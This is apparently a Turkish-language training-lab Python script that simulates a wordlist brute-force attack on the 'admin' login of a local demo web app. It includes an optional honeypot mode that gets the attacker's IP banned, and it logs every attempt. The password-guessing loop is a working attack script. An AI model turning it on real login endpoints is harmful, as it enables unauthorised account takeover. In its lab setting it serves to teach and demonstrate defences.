"""
╔══════════════════════════════════════════════════════╗
║       BRUTE FORCE SALDIRI SİMÜLASYONU               ║
║  YALNIZCA EĞİTİM AMAÇLIDIR – SADECE LOCALHOST       ║
╚══════════════════════════════════════════════════════╝

Kullanım:
    python attack/brute_force.py                  → Normal saldırı
    python attack/brute_force.py --honeypot       → Bal Küpü tuzağına düş + ban ye
"""

import requests
import time
import os
import sys
import argparse

from attack_logger import AttackRunClient

HONEYPOT_URL = "http://127.0.0.1:5001/admin-panel-secret"

# ─────────────────────────────────────────────────────
# AYARLAR
# ─────────────────────────────────────────────────────
TARGET_URL   = "http://127.0.0.1:5001/auth/login"
USERNAME     = "admin"
WORDLIST     = os.path.join(os.path.dirname(__file__), "wordlist.txt")
DELAY        = 0.05   # Her deneme arasındaki bekleme süresi (saniye)
SUCCESS_HINT = "Giriş başarılı"   # Başarılı girişte Flash mesajı içeriği

# ─────────────────────────────────────────────────────
# YARDIMCI: Renkli terminal çıktısı
# ─────────────────────────────────────────────────────
GREEN  = "\033[92m"
RED    = "\033[91m"
YELLOW = "\033[93m"
CYAN   = "\033[96m"
DIM    = "\033[2m"
BOLD   = "\033[1m"
RESET  = "\033[0m"


def banner(honeypot_mode: bool = False):
    hp_line = f"  Mod    : {RED}{BOLD}🍯 HONEYPOT MODU AKTİF — IP Anında Banlanacak!{RESET}" if honeypot_mode else f"  Mod    : {DIM}Normal Brute Force{RESET}"
    print(f"""
{CYAN}{BOLD}╔══════════════════════════════════════════════════════╗
║       BRUTE FORCE SALDIRI SİMÜLASYONU               ║
║  YALNIZCA EĞİTİM AMAÇLIDIR – SADECE LOCALHOST       ║
╚══════════════════════════════════════════════════════╝{RESET}
  Hedef  : {YELLOW}{TARGET_URL}{RESET}
  Kullanıcı : {YELLOW}{USERNAME}{RESET}
  Wordlist  : {YELLOW}{WORDLIST}{RESET}
{hp_line}
""")


def load_wordlist(path):
    if not os.path.exists(path):
        print(f"{RED}[HATA] Wordlist dosyası bulunamadı: {path}{RESET}")
        sys.exit(1)
    with open(path, "r", encoding="utf-8") as f:
        passwords = [line.strip() for line in f if line.strip()]
    print(f"{DIM}  {len(passwords)} adet parola yüklendi.{RESET}\n")
    return passwords


def classify_response(response):
    if response is None:
        return 'TIMEOUT'
    if SUCCESS_HINT in response.text:
        return 'SUCCESS'
    if response.status_code == 429:
        return 'RATE_LIMITED'
    if response.status_code == 403:
        return 'FORBIDDEN'
    return 'FAIL'


def print_result(attempt_no, password, result, elapsed_ms):
    ts = f"{elapsed_ms:.0f}ms"
    if result == 'SUCCESS':
        print(f"  {GREEN}{BOLD}[+] #{attempt_no:>3} BAŞARILI!  şifre: '{password}'  ({ts}){RESET}")
    elif result in ('RATE_LIMITED', 'FORBIDDEN'):
        print(f"  {YELLOW}[!] #{attempt_no:>3} ENGELLENDİ  şifre: '{password}'  ({result}, {ts}){RESET}")
    elif result in ('TIMEOUT', 'CONNECTION_ERROR'):
        print(f"  {RED}[?] #{attempt_no:>3} HATA        şifre: '{password}'  ({result}, {ts}){RESET}")
    else:
        print(f"  {RED}[-] #{attempt_no:>3} başarısız  şifre: '{password}'  ({ts}){RESET}")


def print_summary(stats, found_password, duration):
    total = stats['total_attempts']
    avg_ms = (duration / total * 1000) if total else 0
    print(f"""
{CYAN}{'─'*54}
  ÖZET
{'─'*54}{RESET}
  Toplam deneme  : {BOLD}{total}{RESET}
  Geçen süre     : {BOLD}{duration:.2f} saniye{RESET}
  Ortalama/deneme: {BOLD}{avg_ms:.1f} ms{RESET}
  Engellenen     : {BOLD}{stats['blocked_count']}{RESET}
  Hata sayısı    : {BOLD}{stats['error_count']}{RESET}""")
    if found_password:
        print(f"  Sonuç          : {GREEN}{BOLD}PAROLA BULUNDU → '{found_password}'{RESET}")
    else:
        print(f"  Sonuç          : {RED}{BOLD}Parola bulunamadı.{RESET}")
    print(f"{CYAN}{'─'*54}{RESET}\n")


def determine_outcome(found_password, fatal_error, stats):
    if fatal_error:
        return 'error'
    if found_password:
        return 'success_found'
    if stats['blocked_count'] == stats['total_attempts'] and stats['total_attempts'] > 0:
        return 'stopped_blocked'
    return 'completed_no_match'


# ─────────────────────────────────────────────────────
# HONEYPOT ZİYARETİ
# ─────────────────────────────────────────────────────
def trigger_honeypot():
    print(f"\n  {RED}{BOLD}🍯 [HONEYPOT] Gizli admin paneli linki bulundu, ziyaret ediliyor...{RESET}")
    try:
        r = requests.get(HONEYPOT_URL, timeout=5)
        # Sunucu 404 döndürür (ama biz zaten banlandık)
        print(f"  {RED}{BOLD}🍯 [HONEYPOT] IP kara listeye alındı! Sunucu yanıtı: HTTP {r.status_code}{RESET}")
        print(f"  {RED}   Artık bu IP'den yapılacak tüm login denemeleri FORBIDDEN (403) dönecek!{RESET}\n")
    except Exception as e:
        print(f"  {RED}[HONEYPOT HATA] {e}{RESET}\n")


# ─────────────────────────────────────────────────────
# ANA SALDIRI FONKSİYONU
# ─────────────────────────────────────────────────────
def brute_force(honeypot_mode: bool = False):
    banner(honeypot_mode)
    passwords = load_wordlist(WORDLIST)

    # ── HONEYPOT TUZAĞI ──────────────────────────────
    if honeypot_mode:
        trigger_honeypot()
        print(f"  {YELLOW}[*] Şimdi normal saldırıya devam ediliyor (ama IP zaten banlı)...{RESET}\n")

    attack_run = AttackRunClient(
        script_name='brute_force.py' + (' [honeypot]' if honeypot_mode else ''),
        target_url=TARGET_URL,
        username=USERNAME,
        wordlist_path=WORDLIST,
        wordlist_size=len(passwords),
        thread_count=1,
        delay_seconds=DELAY,
    )
    attack_run.start()

    session = requests.Session()  # Cookie'leri korumak için oturum kullan
    found_pass = None
    start_time = time.time()
    fatal_error = False
    stats = {
        'total_attempts': 0,
        'success_count': 0,
        'blocked_count': 0,
        'rate_limited_count': 0,
        'forbidden_count': 0,
        'error_count': 0,
    }

    try:
        for password in passwords:
            attempt_no = stats['total_attempts'] + 1
            t0 = time.time()
            response = None
            status_code = 0
            result = 'FAIL'

            try:
                response = session.post(
                    TARGET_URL,
                    data={'username': USERNAME, 'password': password},
                    headers=attack_run.build_login_headers(thread_id=1),
                    allow_redirects=True,
                    timeout=5,
                )
                status_code = response.status_code
                result = classify_response(response)
            except requests.exceptions.ConnectionError:
                result = 'CONNECTION_ERROR'
                fatal_error = True
                print(f"{RED}[BAĞLANTI HATASI] Sunucu çalışmıyor mu? ({TARGET_URL}){RESET}")
            except requests.exceptions.Timeout:
                result = 'TIMEOUT'
                print(f"{YELLOW}[ZAMAN AŞIMI] {password} denemesinde sunucu yanıt vermedi.{RESET}")

            elapsed_ms = (time.time() - t0) * 1000
            stats['total_attempts'] += 1

            if result == 'SUCCESS':
                stats['success_count'] += 1
                found_pass = password
            elif result == 'RATE_LIMITED':
                stats['blocked_count'] += 1
                stats['rate_limited_count'] += 1
            elif result == 'FORBIDDEN':
                stats['blocked_count'] += 1
                stats['forbidden_count'] += 1
            elif result in ('TIMEOUT', 'CONNECTION_ERROR'):
                stats['error_count'] += 1

            attack_run.log_event(
                attempt_no=attempt_no,
                thread_id=1,
                password=password,
                status_code=status_code,
                result=result,
                elapsed_ms=elapsed_ms,
                captcha_solved=False,
            )
            print_result(attempt_no, password, result, elapsed_ms)

            if found_pass or fatal_error:
                break

            time.sleep(DELAY)
    finally:
        duration = time.time() - start_time
        outcome = determine_outcome(found_pass, fatal_error, stats)
        attack_run.finish(
            outcome=outcome,
            found_password=found_pass,
            duration_seconds=duration,
            total_attempts=stats['total_attempts'],
            success_count=stats['success_count'],
            blocked_count=stats['blocked_count'],
            rate_limited_count=stats['rate_limited_count'],
            forbidden_count=stats['forbidden_count'],
            error_count=stats['error_count'],
        )

    print_summary(stats, found_pass, time.time() - start_time)
    print(f"  {DIM}Log kayıtlarını görmek için:{RESET}")
    print(f"  {CYAN}http://127.0.0.1:5001/logs{RESET}")
    print(f"  {CYAN}http://127.0.0.1:5001/attacker-logs{RESET}\n")


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Brute Force Simülatörü (Eğitim Amaçlı)")
    parser.add_argument(
        "--honeypot",
        action="store_true",
        help="Aktifleştirilirse script önce gizli honeypot linkine gider ve IP'yi banlatır.",
    )
    args = parser.parse_args()
    brute_force(honeypot_mode=args.honeypot)
